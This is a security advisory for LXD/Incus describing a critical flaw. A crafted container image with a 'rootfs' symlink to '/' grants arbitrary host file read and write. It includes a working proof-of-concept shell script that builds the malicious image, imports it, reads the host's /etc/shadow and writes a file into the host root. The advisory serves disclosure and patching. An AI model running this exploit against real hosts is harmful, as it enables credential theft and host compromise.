---
id: "ghsa-vghh-5rfx-xhq8"
title: "GHSA-vghh-5rfx-xhq8: LXD has arbitrary file read+write on host via rootfs/ symlink in malicious image"
aliases:
  - "GHSA-vghh-5rfx-xhq8"
order: 79738893
ghsa:
  id: "GHSA-vghh-5rfx-xhq8"
  severity: "CRITICAL"
  published: "2026-11-06T19:36:07Z"
  modified: "2026-11-06T19:36:07Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/canonical/lxd"
  cwes:
    - "CWE-73"
---

# GHSA-vghh-5rfx-xhq8: LXD has arbitrary file read+write on host via rootfs/ symlink in malicious image

| Field | Value |
| --- | --- |
| Advisory | GHSA-vghh-5rfx-xhq8 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-73](https://cwe.mitre.org/data/definitions/73.html) |
| Published | 2026-11-06T19:36:07Z |
| Modified | 2026-11-06T19:36:07Z |
| Reviewed by GitHub | 2026-11-06T19:36:07Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/canonical/lxd | introduced 0, fixed 0.0.0-20260630083100-c5184be310b1 |  |

## Details

Reported from https://github.com/lxc/incus/security/advisories/GHSA-2q3f-q5pq-g8wv

##### Summary

A specially crafted image can be used to read or create/write arbitrary files on the host; possibly leading to arbitrary command execution.


##### Details

Incus validates an image as soon as it sees a normal `metadata.yaml` and
a `rootfs/` entry, but full extraction can later process a duplicate top-level
`rootfs` symlink. Later, the stopped-container file API opens
`d.RootfsPath()` and passes that file descriptor to `forkfile`, which chroots to
it.

```
metadata.yaml
rootfs/
rootfs -> /
```

In practice, this allows a malicious actor to access the host's filesystem
with root privileges.


##### PoC

Below, we map the container's rootfs to `/` on the host, but it can be
mapped anywhere. We then retrieve the host's `/etc/shadow` file and
create a file in `/`.

```
#!/bin/sh
set -eu

tmpdir=$(mktemp -d)
cleanup() {
    rm -rf "${tmpdir}"
}
trap cleanup EXIT INT QUIT TERM HUP

mkdir -p "${tmpdir}/img/rootfs"
cat<<__EOF__>"${tmpdir}/img/metadata.yaml"
architecture: x86_64
creation_date: 1
properties:
  description: PoC rootfs symlink host afrw
__EOF__

cd "${tmpdir}/img"
tar --owner=0 --group=0 -f- -c * >../afrw-rootfs-symlink.tar

# inject rootfs symlink
rmdir rootfs
ln -s / rootfs
tar --owner=0 --group=0 -f ../afrw-rootfs-symlink.tar --append rootfs


incus image import ../afrw-rootfs-symlink.tar --alias afrw-rootfs-symlink
incus init afrw-rootfs-symlink afrw-rootfs-symlink


# read
incus file pull afrw-rootfs-symlink/etc/shadow "${tmpdir}/shadow"
cat "${tmpdir}/shadow"

# write
printf 'afrw-rootfs-symlink\n' >"${tmpdir}/afrw-rootfs-symlink"
incus file push "${tmpdir}/afrw-rootfs-symlink" afrw-rootfs-symlink/
```

##### Impact

Arbitrary file read and write on the host via unsanitized symlink;
possibly leading to command execution.

## References

- WEB: <https://github.com/canonical/lxd/security/advisories/GHSA-vghh-5rfx-xhq8>
- WEB: <https://github.com/lxc/incus/security/advisories/GHSA-2q3f-q5pq-g8wv>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-48749>
- WEB: <https://github.com/canonical/lxd/commit/190e2451544a60f6f924ef50a2112fb65d1923cd>
- WEB: <https://github.com/canonical/lxd/commit/254b85c9301397e25304116b63da9154093199da>
- WEB: <https://github.com/canonical/lxd/commit/3dbf4cea14124abda420dd5048d7e657cd30c1b7>
- WEB: <https://github.com/canonical/lxd/commit/4cd63344f8a523acf39fdc02a80fd64b2e3b584f>
- WEB: <https://github.com/canonical/lxd/commit/51dc11ed5258fbb54dd8993b802af02d6d7b0235>
- WEB: <https://github.com/canonical/lxd/commit/62bcee5471c2581fce10a648f6b27410ce081b87>
- WEB: <https://github.com/canonical/lxd/commit/8751ea69e24583996a20fb5519dcf2d89470d8e9>
- WEB: <https://github.com/canonical/lxd/commit/b499ec4b91dcc90f43aea444b1e19a58109772c2>
- WEB: <https://github.com/canonical/lxd/commit/e2aeca6b78677751bab36a7e4efaad0c840ed9fd>
- WEB: <https://github.com/canonical/lxd/commit/edb6d994f77333c9c33f4d9a137c754d142f3818>
- PACKAGE: <https://github.com/canonical/lxd>

## Additional data

- **aliases**: (none)
